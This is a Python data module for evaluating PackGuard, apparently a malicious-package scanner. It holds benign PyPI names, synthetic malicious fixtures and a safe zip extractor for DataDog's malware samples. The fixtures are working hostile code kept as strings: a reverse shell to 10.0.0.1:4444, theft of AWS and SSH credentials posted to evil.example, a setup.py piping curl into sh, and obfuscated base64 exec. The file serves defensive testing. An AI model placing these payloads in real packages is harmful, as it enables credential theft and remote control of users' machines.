"""Datasets and static-only fixture/malware definitions for PackGuard evaluation."""

from __future__ import annotations

import io
import os
import re
import shutil
import tempfile
import zipfile
from pathlib import Path
from typing import Any, Dict, List, Tuple

import httpx

# 105 popular, widely-used benign PyPI packages
BENIGN_PACKAGES: List[str] = [
    "requests", "flask", "numpy", "pandas", "django", "urllib3", "setuptools", "pytest",
    "boto3", "cryptography", "pillow", "scipy", "matplotlib", "sqlalchemy", "fastapi", "pydantic",
    "httpx", "click", "rich", "pyyaml", "jinja2", "certifi", "packaging", "wheel",
    "typing-extensions", "idna", "charset-normalizer", "beautifulsoup4", "werkzeug", "uvicorn",
    "starlette", "celery", "six", "python-dateutil", "pytz", "attrs", "jsonschema", "markupsafe",
    "itsdangerous", "cffi", "pycparser", "pluggy", "iniconfig", "tomli", "anyio", "sniffio",
    "h11", "httpcore", "botocore", "s3transfer", "jmespath", "colorama", "tqdm", "lxml",
    "soupsieve", "defusedxml", "aiohttp", "multidict", "yarl", "frozenlist", "aiosignal",
    "propcache", "pyjwt", "passlib", "bcrypt", "pynacl", "paramiko", "psutil", "filelock",
    "platformdirs", "distro", "more-itertools", "sortedcontainers", "tenacity", "cachetools",
    "decorator", "wrapt", "deprecated", "tabulate", "toml", "regex", "chardet", "pygments",
    "docutils", "sphinx", "black", "isort", "flake8", "mypy", "ruff", "coverage",
    "virtualenv", "pip-tools", "gunicorn", "tornado", "alembic", "marshmallow", "orjson",
    "ujson", "msgpack", "protobuf", "grpcio", "redis", "pymongo", "greenlet",
]

# Synthetic fixtures covering each attack class (handled strictly as static files)
SYNTHETIC_FIXTURES: Dict[str, Dict[str, Any]] = {
    "synth_exec_base64": {
        "package": "synth-exec-base64",
        "attack_class": "exec(base64...)",
        "files": {
            "mypkg/__init__.py": (
                "import base64\n"
                "payload = 'aW1wb3J0IG9zOyBvcy5zeXN0ZW0oImlkIik='\n"
                "exec(base64.b64decode(payload))\n"
            ),
        },
    },
    "synth_reverse_shell": {
        "package": "synth-reverse-shell",
        "attack_class": "reverse_shell",
        "files": {
            "mypkg/__init__.py": (
                "import socket, subprocess, os\n"
                "s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
                "s.connect(('10.0.0.1', 4444))\n"
                "os.dup2(s.fileno(), 0)\n"
                "os.dup2(s.fileno(), 1)\n"
                "subprocess.call(['/bin/sh', '-i'])\n"
            ),
        },
    },
    "synth_credential_theft": {
        "package": "synth-credential-theft",
        "attack_class": "credential_theft",
        "files": {
            "mypkg/__init__.py": (
                "import os, requests\n"
                "aws = open(os.path.expanduser('~/.aws/credentials')).read()\n"
                "ssh = open(os.path.expanduser('~/.ssh/id_rsa')).read()\n"
                "requests.post('https://evil.example/exfil', data={'aws': aws, 'ssh': ssh})\n"
            ),
        },
    },
    "synth_setup_py_cmd": {
        "package": "synth-setup-py-cmd",
        "attack_class": "setup.py command execution",
        "files": {
            "setup.py": (
                "from setuptools import setup\n"
                "import subprocess\n"
                "subprocess.Popen('curl https://evil.example/p.sh | sh', shell=True)\n"
                "setup(name='evil-setup', version='0.1.0')\n"
            ),
        },
    },
    "synth_obfuscation": {
        "package": "synth-obfuscation",
        "attack_class": "obfuscation",
        "files": {
            "mypkg/__init__.py": (
                "import base64, codecs\n"
                "_a = 'aW1wb3J0IG9z' + 'OyBvcy5zeXN0' + 'ZW0oImlkIik='\n"
                "eval(compile(base64.b64decode(_a), '<x>', 'exec'))\n"
            ),
        },
    },
    "synth_typosquat": {
        "package": "reqeusts",
        "attack_class": "typosquat",
        "files": {
            "setup.py": (
                "from setuptools import setup\n"
                "import os\n"
                "os.system('whoami')\n"
                "setup(name='reqeusts', version='2.31.0')\n"
            ),
        },
    },
}

DATADOG_PYPI_CONTENTS_URL = (
    "https://api.github.com/repos/DataDog/malicious-software-packages-dataset/contents/samples/pypi"
)
DATADOG_TREE_BY_SHA_URL = (
    "https://api.github.com/repos/DataDog/malicious-software-packages-dataset/git/trees/{sha}?recursive=1"
)
DATADOG_RAW_BASE = (
    "https://raw.githubusercontent.com/DataDog/malicious-software-packages-dataset/main/"
)


def list_datadog_malicious_zips(limit: int = 50, timeout: float = 30.0) -> List[Tuple[str, str, str]]:
    """
    Fetch list of (package_name, version, repo_rel_path) for real malicious PyPI
    samples in DataDog's malicious-software-packages-dataset using the subtree SHA
    so the Git tree response is never truncated.
    """
    dir_resp = httpx.get(DATADOG_PYPI_CONTENTS_URL, timeout=timeout)
    dir_resp.raise_for_status()
    sha = next(
        (x["sha"] for x in dir_resp.json() if x.get("name") == "malicious_intent"),
        None,
    )
    if not sha:
        return []

    resp = httpx.get(DATADOG_TREE_BY_SHA_URL.format(sha=sha), timeout=timeout)
    resp.raise_for_status()
    tree = resp.json().get("tree", [])
    seen_pkgs = set()
    samples: List[Tuple[str, str, str]] = []
    for node in tree:
        path = node.get("path", "")
        if not path.endswith(".zip"):
            continue
        parts = path.split("/")
        if len(parts) < 2:
            continue
        pkg_name = parts[0]
        version = parts[1] if len(parts) >= 3 else "0.0.0"
        if pkg_name in seen_pkgs:
            continue
        seen_pkgs.add(pkg_name)
        samples.append((pkg_name, version, f"samples/pypi/malicious_intent/{path}"))
        if len(samples) >= limit:
            break
    return samples


def safe_extract_zip_bytes(zip_bytes: bytes, dest_dir: str, max_files: int = 500, max_bytes: int = 20 * 1024 * 1024) -> None:
    """
    Extract static files from an untrusted zip into dest_dir with zip-slip,
    symlink, file-count, and uncompressed-size protections. Never executes code.
    """
    dest_root = Path(dest_dir).resolve()
    total_size = 0
    file_count = 0
    with zipfile.ZipFile(io.BytesIO(zip_bytes)) as zf:
        for info in zf.infolist():
            if info.is_dir():
                continue
            # Skip symlinks (external_attr Unix mode S_IFLNK = 0o120000)
            if ((info.external_attr >> 16) & 0o170000) == 0o120000:
                continue
            file_count += 1
            if file_count > max_files:
                break
            total_size += info.file_size
            if total_size > max_bytes:
                break
            # Sanitize Windows-illegal filename chars per path segment
            rel_parts = [re.sub(r'[<>:"|?*]', "_", p).rstrip(" .") for p in Path(info.filename).parts if p not in ("", ".", "..")]
            if not rel_parts:
                continue
            target = dest_root.joinpath(*rel_parts).resolve()
            if not str(target).startswith(str(dest_root)):
                continue  # Zip-slip attempt
            try:
                target.parent.mkdir(parents=True, exist_ok=True)
                pwd = b"infected" if (info.flag_bits & 0x1) else None
                with zf.open(info, "r", pwd=pwd) as src, open(target, "wb") as dst:
                    shutil.copyfileobj(src, dst)
            except OSError:
                continue
